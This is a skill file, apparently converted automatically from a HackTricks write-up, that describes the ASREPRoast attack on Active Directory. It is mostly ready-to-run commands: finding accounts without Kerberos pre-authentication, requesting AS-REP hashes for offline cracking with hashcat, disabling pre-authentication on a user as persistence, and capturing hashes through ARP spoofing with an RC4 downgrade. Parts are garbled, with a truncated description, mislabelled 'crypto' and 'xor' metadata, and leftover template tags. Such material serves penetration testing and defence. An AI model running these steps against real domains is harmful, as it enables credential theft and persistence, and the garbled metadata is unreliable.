---
id: challenge-asreproast-e2cfaf
name: ASREPRoast
description: ASREPRoast is a security attack that exploits users who lack the Kerberos pre-authentication required attribute. Essentially, this vulnerability allows attackers to request authentication for a user from the Domain Controller (DC) without needing the user's password. The DC then responds with a message encrypted with the user's password-derived key, which attackers can attempt to crack offline to discover the user's password. The main requirements for this attack are: Lack of Kerberos pre-authentication: Target users must not have this security feature enabled. Connection to the Domain Control
category: crypto
triggers: [asreproast, xor, unknown]
tools: [python, hashcat, john]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-4313bfc1b2c5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ASREPRoast

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4313bfc1b2c5.json` (`TECH-42A92CF669937586`)
**Source validation:** `imported`

## When to use

- ASREPRoast
- xor
- Unknown

## Steps

### 1. Enumerating vulnerable users (need domain credentials)

{% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
Get-DomainUser -PreauthNotRequired -verbose #List vuln users using PowerView
```

### 2. Enumerating vulnerable users (need domain credentials) (command 2)

{% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host {target_ip} get search --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' --attr sAMAccountName
```

### 3. Request AS\_REP message

{% code title="Using Linux" %} {% code title="Using Windows" %} {% hint style="warning" %} AS-REP Roasting with Rubeus will generate a 4768 with an encryption type of 0x17 and preauth type of 0. {% endhint %}

```bash
#Try all the usernames in usernames.txt
python GetNPUsers.py jurassic.park/ -usersfile usernames.txt -format hashcat -outputfile hashes.asreproast
#Use domain creds to extract targets and target them
python GetNPUsers.py jurassic.park/triceratops:Sh4rpH0rns -request -format hashcat -outputfile hashes.asreproast
```

### 4. Request AS\_REP message (command 2)

{% code title="Using Linux" %} {% code title="Using Windows" %} {% hint style="warning" %} AS-REP Roasting with Rubeus will generate a 4768 with an encryption type of 0x17 and preauth type of 0. {% endhint %}

```bash
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast [/user:username]
Get-ASREPHash -Username VPN114user -verbose #From ASREPRoast.ps1 (https://github.com/HarmJ0y/ASREPRoast)
```

### 5. Persistence

Force preauth not required for a user where you have GenericAll permissions (or permissions to write properties): {% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
Set-DomainObject -Identity  -XOR @{useraccountcontrol=4194304} -Verbose
```

### 6. Persistence (command 2)

Force preauth not required for a user where you have GenericAll permissions (or permissions to write properties): {% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host {target_ip} add uac -f DONT_REQ_PREAUTH
```

### 7. ASREProast without credentials

An attacker can use a man-in-the-middle position to capture AS-REP packets as they traverse the network without relying on Kerberos pre-authentication being disabled. It therefore works for all users on the VLAN.\ ASRepCatcher allows us to do so. Moreover, the tool forces client workstations to use RC4 by altering the Kerberos negotiation.

```bash
# Actively acting as a proxy between the clients and the DC, forcing RC4 downgrade if supported
ASRepCatcher relay -dc $DC_IP

# Disabling ARP spoofing, the mitm position must be obtained differently
ASRepCatcher relay -dc $DC_IP --disable-spoofing

# Passive listening of AS-REP packets, no packet alteration
ASRepCatcher listen
```

## Placeholders to review

`DONT_REQ_PREAUTH`, `RC4`, `DC_IP`, `ARP`, `REP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
